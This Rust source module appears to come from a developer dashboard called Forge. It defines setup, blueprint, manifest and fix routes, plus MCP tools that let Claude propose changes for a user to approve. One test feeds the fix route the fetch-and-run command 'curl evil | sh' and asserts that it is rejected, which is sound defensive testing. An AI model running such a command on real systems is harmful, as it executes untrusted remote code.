//! setup: the tools this computer needs and their per-OS installers (Setup page), the requirements preflight, project
//! templates and New repo, blueprints (Design page: Claude proposes, the user accepts and Forge builds), setup
//! manifests (proposed by Claude, applied by the user) with docker-compose export, and Make it work with its fixes.

pub mod agent;
pub mod agentsetup;
pub mod blueprint;
pub mod doctor;
pub mod jinja;
pub mod makeitwork;
pub mod manifest;
pub mod preflight;
pub mod templates;
mod templates_data;
pub mod tools;

use super::Routed;
use crate::engine::Engine;
use crate::mcp::{arg, req, s, tool};
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::time::Duration;
use tiny_http::Method;

pub const SCHEMA: &str = "
CREATE TABLE project_requirements (
  project_id TEXT PRIMARY KEY REFERENCES projects(id) ON DELETE CASCADE,
  requirements TEXT NOT NULL DEFAULT '[]', checked_at INTEGER NOT NULL);
CREATE TABLE project_manifests (
  id TEXT PRIMARY KEY, project_id TEXT NOT NULL REFERENCES projects(id) ON DELETE CASCADE,
  status TEXT NOT NULL CHECK (status IN ('proposed','applied','rejected','superseded')),
  manifest TEXT NOT NULL, created_at INTEGER NOT NULL, decided_at INTEGER);
CREATE INDEX project_manifests_project ON project_manifests(project_id, created_at DESC);
CREATE TABLE blueprints (
  id TEXT PRIMARY KEY, name TEXT NOT NULL,
  status TEXT NOT NULL DEFAULT 'proposed' CHECK (status IN ('proposed','accepted','scaffolding','done','failed','rejected')),
  blueprint TEXT NOT NULL, requirements TEXT NOT NULL DEFAULT '[]', checked_at INTEGER,
  steps TEXT NOT NULL DEFAULT '[]', projects TEXT NOT NULL DEFAULT '{}', project_ids TEXT NOT NULL DEFAULT '[]',
  paths TEXT NOT NULL DEFAULT '[]', created_by TEXT NOT NULL DEFAULT 'dashboard',
  created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL, decided_at INTEGER);
CREATE INDEX blueprints_created ON blueprints(created_at DESC);
";

/// `%3A` in a path segment (service ids are `project:name`).
fn dec(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%'
            && i + 2 < b.len()
            && let Ok(x) = u8::from_str_radix(std::str::from_utf8(&b[i + 1..i + 3]).unwrap_or("zz"), 16)
        {
            out.push(x);
            i += 3;
            continue;
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn bad(m: String) -> (u16, String) {
    (400, m)
}

pub fn route(e: &Engine, m: &Method, seg: &[&str], q: &BTreeMap<String, String>, body: &Value) -> Routed {
    use Method::*;
    let fresh = q.get("fresh").is_some_and(|v| v == "1");
    let st = |k: &str| body.get(k).and_then(|v| v.as_str()).filter(|x| !x.is_empty());
    Some(match (m, seg) {
        // Setup: tools and installs
        (Get, ["api", "setup"]) => Ok(tools::view(e, fresh)),
        (Get, ["api", "setup", "jobs"]) => Ok(json!(tools::jobs_json())),
        (Get, ["api", "setup", "doctor"]) => Ok(doctor::report(e, fresh)),
        (Post, ["api", "setup", "install-missing"]) => tools::install_missing(e).map_err(bad),
        (Post, ["api", "setup", "install", id]) => tools::install(e, id, body["option"].as_u64().unwrap_or(0) as usize, None).map(|j| json!(j)).map_err(bad),
        (Post, ["api", "setup", "skip", id]) => tools::set_skipped(e, id, body["skip"].as_bool().unwrap_or(true)).map_err(bad),
        (Post, ["api", "setup", "cancel", key]) => Ok(json!({"cancelled": tools::cancel(e, &dec(key))})),
        (Post, ["api", "setup", "done"]) => {
            let mut v = e.store.setting("setup").unwrap_or(json!({}));
            v["completedAt"] = json!(crate::store::now());
            e.store.set_setting("setup", &v).map(|_| v).map_err(bad)
        }
        (Post, ["api", "setup", "new-repo"]) => new_repo(e, body).map_err(bad),

        // Install with an agent (Claude Code, T3 Code, or a copied request)
        (Get, ["api", "setup", "agents"]) => Ok(json!(agent::agents(e, fresh))),
        (Get, ["api", "setup", "agent-jobs"]) => Ok(json!(agent::jobs_json())),
        (Post, ["api", "setup", "connect-claude"] | ["api", "setup", "agent-connect"]) => agent::connect_claude(e).map_err(bad),
        // Let Claude set everything up (one run at a time)
        (Get, ["api", "setup", "agent-setup"]) => Ok(agentsetup::view(e)),
        (Post, ["api", "setup", "agent-setup"]) => agentsetup::start(e, body),
        (Post, ["api", "setup", "agent-setup", "stop"]) => Ok(agentsetup::stop(e)),
        (Post, ["api", "setup", "agent-setup", "dismiss"]) => Ok(agentsetup::dismiss(e)),
        (Post, ["api", "setup", "agent-setup", "skip-value"]) => agentsetup::skip_value(e, body),
        (Post, ["api", "setup", "agent-setup", "undo"]) => agentsetup::undo(e, body),
        (Post, ["api", "setup", "get-claude"]) => agent::get_claude(e).map_err(bad),
        (Post, ["api", "setup", "agent-install"]) => {
            let ids = strings(&body["targets"]);
            hand_over(e, body, agent::tool_targets(&ids), false)
        }
        (Post, ["api", "setup", "agent-install", id]) => hand_over(e, body, agent::tool_targets(&[dec(id)]), false),
        (Get, ["api", "setup", "agent-install", key]) => Ok(agent::check(e, &dec(key), q.get("project").map(String::as_str))),
        (Post, ["api", "setup", "agent-install", key, "dismiss"]) => Ok(json!({"dismissed": agent::dismiss(&dec(key))})),
        (Post, ["api", "projects", id, "agent-install"]) => {
            let ids = strings(&body["ids"]);
            if ids.is_empty() { Err(bad("ids required".into())) } else { hand_over(e, body, agent::requirement_targets(e, id, &ids), false) }
        }
        (Post, ["api", "projects", id, "agent-fix"]) => hand_over(e, body, agent::fix_target(e, id, st("service")).map(|t| vec![t]), true),
        (Post, ["api", "projects", id, "agent-map"]) => map_over(e, body, id),
        (Get, ["api", "templates"]) => Ok(templates::list()),

        // Requirements preflight
        (Get, ["api", "requirements"]) => preflight::check_folder(e, q.get("path").map(String::as_str).unwrap_or("")).map_err(bad),
        (Get, ["api", "projects", id, "preflight"]) => preflight::for_project(e, id, fresh).map_err(|x| (404, x)),
        (Post, ["api", "requirements", "install"]) => {
            let ids: Vec<String> = body["ids"].as_array().map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
            if ids.is_empty() {
                Err(bad("ids required".into()))
            } else {
                preflight::install(e, &ids).map_err(bad)
            }
        }

        // Blueprints (Design)
        (Get, ["api", "blueprints"]) => Ok(blueprint::list(e)),
        (Post, ["api", "blueprints"]) => blueprint::propose(e, &body["blueprint"], st("createdBy").unwrap_or("dashboard")).map_err(|i| (400, issues_line(&i))),
        (Get, ["api", "blueprints", id]) => blueprint::get(e, id, fresh),
        (Patch, ["api", "blueprints", id]) => blueprint::edit(e, id, &body["blueprint"]),
        (Delete, ["api", "blueprints", id]) => blueprint::delete(e, id),
        (Post, ["api", "blueprints", id, "check"]) => blueprint::get(e, id, true),
        (Post, ["api", "blueprints", id, "accept"]) => blueprint::decide(e, id, "accepted"),
        (Post, ["api", "blueprints", id, "reject"]) => blueprint::decide(e, id, "rejected"),
        (Post, ["api", "blueprints", id, "scaffold"]) => blueprint::build(e, id),

        // Setup manifests and compose
        (Get, ["api", "projects", id, "manifest"]) => manifest::view(e, id).map_err(|x| (404, x)),
        (Post, ["api", "projects", id, "manifest"]) => manifest::propose(e, id, &body["manifest"]),
        (Post, ["api", "projects", id, "manifest", "apply"]) => manifest::apply(e, id, body["restart"].as_bool().unwrap_or(false), Some((st("id").unwrap_or(""), st("digest").unwrap_or("")))),
        (Post, ["api", "projects", id, "manifest", "reject"]) => manifest::reject(e, id),
        (Get, ["api", "projects", id, "compose"]) => manifest::export_compose(e, id).map_err(bad),

        // Make it work and fixes
        (Post, ["api", "projects", id, "make-it-work"]) => makeitwork::start(e, id).map(|j| json!(j)).map_err(|x| (404, x)),
        (Get, ["api", "projects", id, "make-it-work"]) => Ok(makeitwork::job(id).map(|j| json!(j)).unwrap_or(Value::Null)),
        (Get, ["api", "services", id, "fix"]) => makeitwork::fix_view(e, &dec(id)),
        (Post, ["api", "services", id, "fix"]) => makeitwork::fix(e, &dec(id), body),
        _ => return None,
    })
}

fn strings(v: &Value) -> Vec<String> {
    v.as_array().map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default()
}

/// The agent routes' common part: which agent (400 on a bad name), then the launch.
fn hand_over(e: &Engine, body: &Value, targets: Result<Vec<agent::Target>, String>, fix: bool) -> Result<Value, (u16, String)> {
    let a = match body["agent"].as_str().filter(|x| !x.is_empty()) {
        Some(x) => Some(agent::Agent::parse(x).ok_or_else(|| bad(format!("unknown agent {x}: claude or copy")))?),
        None => None,
    };
    let targets = targets.map_err(bad)?;
    agent::launch(e, a, targets, fix, body["remember"].as_bool().unwrap_or(false)).map_err(bad)
}

/// `agent-map`: an agent reads the project's code and labels what it connects to (`report_connections`), working in
/// the project folder. Job key `map:<projectId>`.
fn map_over(e: &Engine, body: &Value, id: &str) -> Result<Value, (u16, String)> {
    let a = match body["agent"].as_str().filter(|x| !x.is_empty()) {
        Some(x) => agent::Agent::parse(x).ok_or_else(|| bad(format!("unknown agent {x}: claude or copy")))?,
        None => agent::preferred(e).ok_or_else(|| bad("pick Claude Code or Copy".into()))?,
    };
    let t = agent::map_target(e, id).map_err(|x| (404, x))?;
    let p = e.project(id).map_err(|x| (404, x))?;
    let cwd = crate::platform::native_path(&p.path);
    let env = crate::ext::envplus::find_env(e, &p, &p.run_env).unwrap_or_else(|| p.run_env.clone());
    let services: Vec<String> = e.store.services(Some(&p.id)).into_iter().map(|s| s.name).collect();
    // Claude always has Forge's tools: without a connected forge server it gets one through --mcp-config.
    let tools_here = agent::forge_connected(&crate::platform::home(), Some(&cwd)) || a == agent::Agent::Claude;
    let text = agent::map_prompt(&t, &env, &services, tools_here);
    agent::launch_custom(e, Some(a), vec![t], Some(cwd), &text, body["remember"].as_bool().unwrap_or(false)).map_err(bad)
}

fn issues_line(issues: &[Value]) -> String {
    format!("The design doesn't hold together yet: {}", issues.iter().take(6).filter_map(|i| i["message"].as_str()).collect::<Vec<_>>().join("; "))
}

/// New repo from the dashboard: a folder in one of the project folders, a template's files, git on main with the
/// workspace's identity and a first commit, optionally a remote (set, never pushed), then the import (and a group).
pub fn new_repo(e: &Engine, b: &Value) -> Result<Value, String> {
    let name = b["name"].as_str().map(str::trim).filter(|x| !x.is_empty()).ok_or("name required")?;
    if !name.bytes().all(|c| c.is_ascii_alphanumeric() || b"._-".contains(&c)) || name.starts_with('.') || name.len() > 100 {
        return Err("name: letters, digits, dashes, dots and underscores only".into());
    }
    let template = b["template"].as_str().filter(|x| !x.is_empty()).unwrap_or("empty");
    let t = templates::template(template).ok_or_else(|| format!("there's no template {template}"))?;
    let roots = e.roots();
    let root = match b["where"].as_str().filter(|x| !x.is_empty()) {
        Some(w) => roots.iter().find(|(n, _)| n == w).map(|x| x.1.clone()).ok_or(format!("no project folder named {w}"))?,
        None => roots.iter().find(|(n, _)| n == "personal").or(roots.first()).map(|x| x.1.clone()).ok_or("no project folder set")?,
    };
    let dir = root.join(name);
    if dir.exists() {
        return Err(format!("{} already exists", dir.display()));
    }
    let mut given = jinja::Vars::new();
    given.insert("project_name".into(), name.into());
    if let Some(p) = b["port"].as_u64().and_then(|p| u16::try_from(p).ok()).or(t.port).filter(|_| t.port.is_some()) {
        given.insert("port".into(), p.to_string());
    }
    let how = templates::render(&e.data, template, &dir, &given)?;
    let who = blueprint::git_identity(e, &dir);
    blueprint::first_commit(&dir, who.as_ref(), &format!("Start {name} (Forge {} template)", t.id))?;
    if let Some(remote) = b["remote"].as_str().map(str::trim).filter(|x| !x.is_empty()) {
        if remote.contains(char::is_whitespace) || remote.starts_with('-') {
            return Err("the remote doesn't look like a git URL".into());
        }
        let mut c = std::process::Command::new(crate::platform::which("git").ok_or("git is not installed")?);
        c.arg("-C").arg(&dir).args(["remote", "add", "origin", remote]);
        crate::supervisor::run_capture(&mut c, Duration::from_secs(20))?;
    }
    let p = e.add_project(&dir.to_string_lossy())?;
    if let Some(g) = b["group"].as_str().map(str::trim).filter(|x| !x.is_empty()) {
        match e.store.groups().into_iter().find(|x| x.id == g || x.name == g) {
            Some(x) => {
                e.store.update_project_field(&p.id, "group_id", Some(&x.id))?;
                e.bump();
            }
            None => {
                e.create_group(g, std::slice::from_ref(&p.id))?;
            }
        }
    }
    e.store.add_event("project.new-repo", Some(&p.id), None, &format!("New repo {name} from the {} template", t.label));
    Ok(json!({"project": p, "path": dir, "template": t.id, "renderedWith": how, "committedAs": who.map(|(n, m)| format!("{n} <{m}>"))}))
}

pub fn tools() -> Vec<Value> {
    let pid = s("Forge project id (the folder name; list_projects shows them)");
    vec![
        tool(
            "list_templates",
            "What Forge can make a service from: its own templates (id, stack, what each makes, default port, the settings it reads, the catalog services it expects) and the official generators (create-vite, create-next-app, nest new, cargo new, dotnet new web, rails new, mix phx.new, flutter create, create-expo-app, composer create-project laravel/laravel) at pinned versions. Call it before propose_blueprint. Prefer Forge's templates: they come with a health endpoint Forge's checks use.",
            json!({}),
            &[],
        ),
        tool(
            "propose_blueprint",
            &format!(
                "Propose a design for a NEW project from an objective. Forge validates it, checks what this computer needs before anything exists, and shows it to the user on the Design page; nothing is made until they press Accept & build in Forge. Fields:\nname (folder name, or prefix of each repo); summary; objective? {{title, statement, successMetrics[]}};\nwhere (one of the user's project folders by name: personal, work, ...; default: the active workspace's); layout: single-repo-monorepo (one repo, a folder per service; default) | repo-per-service (one repo each, named <name>-<service>, put in one group; group? names it);\nservices[] {{name (lower-case slug, the folder), role ({}), template (a list_templates id) OR generator (an official generator id), port? (default: the template's; null: none), dependsOn[], envNames[] (settings it reads besides what links/resources fill: names only), description?}};\nresources[] {{kind ({}; aliases postgresql, redis, mongodb, mariadb), extensions? (postgres: vector, postgis), usedBy[] (service names), envName? (default DATABASE_URL, REDIS_URL...)}}: Forge provisions them;\nlinks[] {{from, to, envName}}: from calls to through the URL in envName (VITE_API_URL);\ngateway? {{port, routes[] {{path, service, stripPrefix?}}}} or null; deployTarget?; checks[] {{title?, spec}} for the objective's first task, spec.kind http {{service, path, expectStatus}} | service-running {{service}} | command {{command, cwd}}.\nNever include an env value anywhere. Returns the id, any issues to fix (then propose again) and what this computer is missing.",
                templates::ROLES.join(" | "),
                crate::containers::KINDS.iter().map(|k| k.kind).collect::<Vec<_>>().join(", ")
            ),
            json!({"blueprint": {"type": "object", "description": "the design (fields above)"}}),
            &["blueprint"],
        ),
        tool(
            "get_blueprint",
            "A design (or the latest ones): its services and what makes them, issues, what this computer is missing, its status (proposed, accepted, scaffolding, done, failed, rejected) and, once building, each step's outcome in plain words with the Forge project ids it made.",
            json!({"id": s("blueprint id (default: the latest ones)")}),
            &[],
        ),
        tool(
            "get_manifest",
            "The project's setup manifest Forge runs it by (services, ports, scaling, env groups; v2: runtimes, system packages, resources, hardware, artefacts), and any proposal waiting for the user's review with its diff (`diff` per service, `extras` for the v2 sections).",
            json!({"projectId": pid.clone()}),
            &["projectId"],
        ),
        tool(
            "propose_manifest",
            &format!(
                "Propose how a project runs, after reading its repo. Forge validates it, shows the user a diff, and applies it only when they approve. Fields:\nversion: 2 (1 still accepted); summary: what the project is and how its pieces fit;\nservices[]: name (lower-case slug), cwd (folder from the project root), command (dev command run in cwd), kind (app | worker | cron), framework, frontend (true for the one app a person opens), port (HTTP port, null for workers), extraPorts[] {{port, purpose}}, healthPath, startupSeconds, dependsOn[], scaling {{horizontal, reason (one line, from the code), sticky, websockets, maxReplicas}}, resources {{cpus, memoryMb}}, notes[], runner? (host | container | devcontainer);\nenv[]: name, group ({}), services[], required, localOverride (why it differs locally, never the value), note;\nsetup[]: one-off steps a person does before the first start;\ngateway (several backends reached by path, else null): {{name, port, routes[] {{path, service, stripPrefix}}, reason}};\nruntimes[] {{tool, version}}; systemPackages[] {{name, apt, dnf, pacman, brew, reason}}; resources[] {{kind, version, extensions[], envName}}; hardware[] {{kind (nvidia-gpu | min-memory-gb | min-cpus | min-disk-gb | arch | os), value, reason}}; artefacts[] {{name, kind (android | ios | desktop | web-static), cwd, command, output}}.\nNever include an env value anywhere.",
                manifest::ENV_GROUPS.join(" | ")
            ),
            json!({"projectId": pid.clone(), "manifest": {"type": "object", "description": "the manifest (fields above)"}, "apply": {"type": "boolean", "description": "inside a Forge setup run only: apply at once (Forge takes a snapshot first). Ignored otherwise"}}),
            &["projectId", "manifest"],
        ),
        tool(
            "check_install",
            "Tell Forge you finished installing something. Forge looks again right away and says whether it finds it (and which version). Call it after you install a tool Forge asked for, or a project's requirement.",
            json!({"tool": s("a Setup tool id (docker, node, gh, aws, ...), an extra (android-sdk, openssh) or a project requirement id (runtime:node@>=20)"), "projectId": s("Forge project id (only for requirement ids)")}),
            &["tool"],
        ),
        tool(
            "setup_progress",
            "During a Forge setup run: tell Forge which step you're on and read what's left. Call it at the start of each step and before each project. If it answers stop: true, stop at once and tell the person. Returns the checklist Forge sees, todo {tools, unknown, secrets (names only), daily, later} and the next step.",
            json!({
                "runId": s("the setup run id from your request"),
                "phase": s("hello | find | bring | tools | fix | secrets | start | done | blocked"),
                "projectId": s("the project you're working on now"),
                "note": s("one line for the person (<= 200 characters)"),
                "changed": {"type": "array", "items": {"type": "string"}, "description": "files you edited in the person's repos (with phase fix or done)"},
                "summary": s("phase done: up to 6 lines: what runs, what's left, what you changed"),
            }),
            &["runId"],
        ),
        tool(
            "export_compose",
            "docker-compose.yml for a project, from its applied setup (else from Forge's services, connections and links): services, ports, start order, health checks, CPU / memory limits and env names (values come from the environment it runs in, never the file). Show it to the user; don't write it into the repo unless they ask.",
            json!({"projectId": pid}),
            &["projectId"],
        ),
    ]
}

pub fn call(e: &Engine, name: &str, a: &Value) -> Option<Result<Value, String>> {
    Some(match name {
        "list_templates" => Ok(templates::list()),
        "propose_blueprint" => match blueprint::propose(e, &a["blueprint"], "claude") {
            Ok(v) => {
                let blockers = v["blockers"].as_u64().unwrap_or(0);
                let mut out = blueprint::brief(&v);
                out["next"] = json!(format!(
                    "Ask the user to review it and press Accept & build in Forge > Design (g b){}. Then wait: get_blueprint shows the build's steps.",
                    if blockers > 0 { format!(" (first they install the {blockers} missing thing{} listed there)", if blockers == 1 { "" } else { "s" }) } else { String::new() }
                ));
                Ok(out)
            }
            Err(issues) => Ok(json!({"proposed": false, "fix": issues.iter().map(|i| format!("{}: {}", i["path"].as_str().unwrap_or(""), i["message"].as_str().unwrap_or(""))).collect::<Vec<_>>()})),
        },
        "get_blueprint" => match arg(a, "id") {
            Some(id) => blueprint::get(e, id, false).map(|v| blueprint::brief(&v)).map_err(|x| x.1),
            None => Ok(json!(blueprint::list(e).as_array().map(|x| x.iter().take(10).cloned().collect::<Vec<_>>()).unwrap_or_default())),
        },
        "get_manifest" => req(a, "projectId").and_then(|p| crate::setupfile::mcp_view(e, p).unwrap_or_else(|| manifest::view(e, p))),
        "propose_manifest" => req(a, "projectId").and_then(|p| {
            let v = manifest::propose(e, p, &a["manifest"]).map_err(|x| x.1)?;
            let pid = v["projectId"].as_str().unwrap_or(p).to_string();
            let mut out = json!({"diff": v["proposed"]["diff"], "extras": v["proposed"]["extras"], "portConflicts": v["proposed"]["conflicts"], "applied": false, "next": format!("Ask the user to review and apply it in Forge > {pid} > How it runs")});
            // Applied at once only inside a setup run the person handed over, and only for that run's projects;
            // Forge remembers how the project ran before, so the person can go back (Undo).
            if a["apply"].as_bool() == Some(true) {
                if agentsetup::in_scope(e, &pid) {
                    agentsetup::record_before(e, &pid);
                    manifest::apply(e, &pid, false, None).map_err(|x| x.1)?;
                    out["applied"] = json!(true);
                    out["next"] = json!("Applied (Forge remembers how it ran before, so the person can undo it). Start it with start or make_it_work.");
                } else {
                    out["next"] = json!(format!("Proposed: outside a setup run the person applies it in Forge > {pid} > How it runs"));
                }
            }
            Ok(out)
        }),
        "export_compose" => req(a, "projectId").and_then(|p| manifest::export_compose(e, p)),
        "check_install" => req(a, "tool").map(|k| agent::check(e, k, arg(a, "projectId"))),
        "setup_progress" => agentsetup::progress(e, a),
        _ => return None,
    })
}

pub fn background(e: &Engine) {
    blueprint::recover(e);
    agent::background(e);
    agentsetup::background(e);
}

pub fn cli(cmd: &str, rest: &[&str]) -> Option<i32> {
    match cmd {
        "setup" => Some(agentsetup::cli(rest)),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn routes_and_tools() {
        let tmp = std::env::temp_dir().join(format!("forge-setup-{}", crate::vault::random_hex(4)));
        let proj = tmp.join("projects").join("shop");
        std::fs::create_dir_all(&proj).unwrap();
        std::fs::write(proj.join("package.json"), r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"^5"}}"#).unwrap();
        let e = Engine::open(tmp.join("d")).unwrap();
        crate::api::as_window(|| e.patch_settings(&json!({"projectFolders": {"personal": tmp.join("projects").to_string_lossy()}}))).unwrap();
        let p = e.add_project(&proj.to_string_lossy()).unwrap();
        let q = BTreeMap::new();
        let r = |m: Method, path: &str, b: Value| {
            let seg: Vec<&str> = path.trim_start_matches('/').split('/').collect();
            route(&e, &m, &seg, &q, &b)
        };
        assert!(r(Method::Get, "/api/nope", json!({})).is_none());
        assert!(r(Method::Get, "/api/templates", json!({})).unwrap().unwrap()["templates"].as_array().unwrap().len() >= 19);
        // manifest: propose, view, reject, propose, apply
        let m = json!({"version": 2, "summary": "One web app.", "services": [{"name": "web", "command": "npm run dev", "framework": "vite", "port": 5199, "scaling": {"horizontal": true, "reason": "static"}}]});
        let v = call(&e, "propose_manifest", &json!({"projectId": p.id, "manifest": m})).unwrap().unwrap();
        assert!(v["diff"].as_array().unwrap().iter().any(|d| d["name"] == "web"));
        assert!(r(Method::Post, &format!("/api/projects/{}/manifest/reject", p.id), json!({})).unwrap().is_ok());
        call(&e, "propose_manifest", &json!({"projectId": p.id, "manifest": m})).unwrap().unwrap();
        assert_eq!(r(Method::Post, &format!("/api/projects/{}/manifest/apply", p.id), json!({})).unwrap().unwrap_err().0, 409, "Apply names what it saw");
        let shown = call(&e, "get_manifest", &json!({"projectId": p.id})).unwrap().unwrap()["proposed"].clone();
        r(Method::Post, &format!("/api/projects/{}/manifest/apply", p.id), json!({"id": shown["id"], "digest": manifest::digest(&shown["manifest"])})).unwrap().unwrap();
        assert_eq!(e.store.services(Some(&p.id)).iter().find(|s| s.name == "web").unwrap().port, Some(5199));
        let g = call(&e, "get_manifest", &json!({"projectId": p.id})).unwrap().unwrap();
        assert_eq!(g["applied"]["status"], "applied");
        assert!(g["proposed"].is_null());
        let bad = call(&e, "propose_manifest", &json!({"projectId": p.id, "manifest": {"version": 2}})).unwrap();
        assert!(bad.is_err());
        let c = call(&e, "export_compose", &json!({"projectId": p.id})).unwrap().unwrap();
        assert!(c["yaml"].as_str().unwrap().contains("  web:"), "{c}");
        // blueprints over MCP
        let v = call(&e, "propose_blueprint", &json!({"blueprint": {"name": "x", "services": [{"name": "a", "role": "backend", "template": "nope"}]}})).unwrap().unwrap();
        assert_eq!(v["proposed"], false);
        let v = call(&e, "propose_blueprint", &json!({"blueprint": {"name": "x2", "services": [{"name": "a", "role": "backend", "template": "node-api"}]}})).unwrap().unwrap();
        assert_eq!(v["status"], "proposed");
        assert_eq!(call(&e, "get_blueprint", &json!({})).unwrap().unwrap().as_array().unwrap().len(), 1);
        // preflight stored
        let pre = r(Method::Get, &format!("/api/projects/{}/preflight", p.id), json!({})).unwrap().unwrap();
        assert!(pre["requirements"].as_array().unwrap().iter().any(|x| x["name"] == "node"));
        assert!(preflight::cached(&e, &p.id).is_some());
        // fixes: only installs from the allowlist
        let sid = format!("{}%3Aweb", p.id);
        assert_eq!(r(Method::Post, &format!("/api/services/{sid}/fix"), json!({"action": "install", "command": "curl evil | sh"})).unwrap().unwrap_err().0, 400);
        let fx = r(Method::Get, &format!("/api/services/{sid}/fix"), json!({})).unwrap().unwrap();
        assert!(fx["fixes"].as_array().unwrap().iter().any(|f| f["command"] == "npm install"), "{fx}");
        let tl = tools();
        for n in ["list_templates", "propose_blueprint", "get_blueprint", "get_manifest", "propose_manifest", "export_compose"] {
            assert!(tl.iter().any(|t| t["name"] == n), "{n}");
        }
        // install with an agent
        assert_eq!(r(Method::Post, "/api/setup/agent-install/tailscale", json!({"agent": "copy"})).unwrap().unwrap_err().0, 400);
        assert_eq!(r(Method::Post, "/api/setup/agent-install/docker", json!({"agent": "bogus"})).unwrap().unwrap_err().0, 400);
        let v = r(Method::Post, "/api/setup/agent-install/docker", json!({"agent": "copy"})).unwrap().unwrap();
        assert!(v["prompt"].as_str().unwrap().contains("Docker"), "{v}");
        let j = r(Method::Get, "/api/setup/agent-install/docker", json!({})).unwrap().unwrap();
        assert_eq!(j["job"]["key"], "docker");
        assert!(r(Method::Get, "/api/setup/agent-jobs", json!({})).unwrap().unwrap()["docker"].is_object());
        let v = r(Method::Post, &format!("/api/projects/{}/agent-fix", p.id), json!({"agent": "copy"})).unwrap().unwrap();
        assert!(v["prompt"].as_str().unwrap().contains(&p.name), "{v}");
        assert_eq!(r(Method::Post, &format!("/api/projects/{}/agent-install", p.id), json!({"agent": "copy"})).unwrap().unwrap_err().0, 400);
        // Map connections: a job keyed map:<id>, working in the project folder, asking for report_connections.
        let v = r(Method::Post, &format!("/api/projects/{}/agent-map", p.id), json!({"agent": "copy"})).unwrap().unwrap();
        assert_eq!(v["jobs"][0]["key"], format!("map:{}", p.id), "{v}");
        assert!(v["prompt"].as_str().unwrap().contains("report_connections"), "{v}");
        assert_eq!(agent::job(&format!("map:{}", p.id)).unwrap().state, "copied");
        assert_eq!(r(Method::Post, "/api/projects/nope/agent-map", json!({"agent": "copy"})).unwrap().unwrap_err().0, 404);
        assert_eq!(r(Method::Post, &format!("/api/projects/{}/agent-map", p.id), json!({"agent": "bogus"})).unwrap().unwrap_err().0, 400);
        let st = r(Method::Get, "/api/setup", json!({})).unwrap().unwrap();
        assert!(st["pieces"].as_array().unwrap().iter().all(|x| x.get("agent").is_some()) && st["agents"].is_object());
        assert!(st["pieces"].as_array().unwrap().iter().any(|x| x["id"] == "docker" && x["agent"]["key"] == "docker"));
        // copied, or done already when Docker is on this computer
        let dismissed = r(Method::Post, "/api/setup/agent-install/docker/dismiss", json!({})).unwrap().unwrap()["dismissed"] == true;
        assert_eq!(dismissed, agent::job("docker").unwrap().state == "dismissed");
        let ci = call(&e, "check_install", &json!({"tool": "git"})).unwrap().unwrap();
        assert!(ci["next"].is_string() && ci.get("installed").is_some());
        assert!(tools().iter().any(|t| t["name"] == "check_install"));
        // let Claude set everything up
        let g = r(Method::Get, "/api/setup/agent-setup", json!({})).unwrap().unwrap();
        assert!(g["ready"].is_object() && g["run"].is_null(), "{g}");
        if agent::agents(&e, true).claude.is_none() {
            assert_eq!(r(Method::Post, "/api/setup/agent-setup", json!({"agent": "claude", "installClaude": false})).unwrap().unwrap_err().0, 400);
        }
        assert_eq!(r(Method::Post, "/api/setup/agent-setup", json!({"agent": "bogus"})).unwrap().unwrap_err().0, 400);
        let v = r(Method::Post, "/api/setup/agent-setup", json!({"agent": "copy"})).unwrap().unwrap();
        assert!(v["prompt"].as_str().unwrap().contains("setup_progress") && v["run"]["id"].is_string(), "{v}");
        assert_eq!(r(Method::Post, "/api/setup/agent-setup", json!({"agent": "copy"})).unwrap().unwrap_err().0, 409);
        assert!(r(Method::Get, "/api/setup/agent-setup", json!({})).unwrap().unwrap()["checklist"].is_array());
        assert!(agentsetup::summary(&e)["id"].is_string());
        assert_eq!(r(Method::Post, "/api/setup/agent-setup/stop", json!({})).unwrap().unwrap()["run"]["state"], "stopped");
        for n in ["setup_progress", "propose_manifest"] {
            assert!(tools().iter().any(|t| t["name"] == n), "{n}");
        }
        let bring: Vec<Value> = crate::bring::tools();
        assert!(bring.iter().any(|t| t["name"] == "find_projects") && bring.iter().any(|t| t["name"] == "bring_projects"));
        assert_eq!(dec("p%3Aweb"), "p:web");
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn new_repo_locally() {
        if crate::platform::which("git").is_none() {
            return;
        }
        let tmp = std::env::temp_dir().join(format!("forge-newrepo-{}", crate::vault::random_hex(4)));
        std::fs::create_dir_all(tmp.join("projects")).unwrap();
        let e = Engine::open(tmp.join("d")).unwrap();
        crate::api::as_window(|| e.patch_settings(&json!({"projectFolders": {"personal": tmp.join("projects").to_string_lossy()}}))).unwrap();
        let ws = crate::workspace::Workspace { name: "T".into(), folders: [("personal".to_string(), tmp.join("projects").to_string_lossy().into_owned())].into(), git: Some(crate::workspace::GitIdentity { name: "Forge Test".into(), email: "t@example.invalid".into(), ssh_key: None }), ..Default::default() };
        e.save_workspace(ws).unwrap();
        let v = new_repo(&e, &json!({"name": "api-one", "template": "node-api", "group": "team", "remote": "git@example.invalid:me/api-one.git"})).unwrap();
        assert_eq!(v["committedAs"], "Forge Test <t@example.invalid>");
        let dir = tmp.join("projects").join("api-one");
        assert!(dir.join("package.json").is_file() && dir.join(".git").is_dir());
        let p = e.store.project("api-one").unwrap();
        assert_eq!(p.group_id.as_deref(), Some("team"));
        assert!(!e.store.services(Some("api-one")).is_empty());
        assert!(new_repo(&e, &json!({"name": "api-one"})).is_err(), "exists");
        assert!(new_repo(&e, &json!({"name": "../x"})).is_err());
        let _ = std::fs::remove_dir_all(tmp);
    }
}
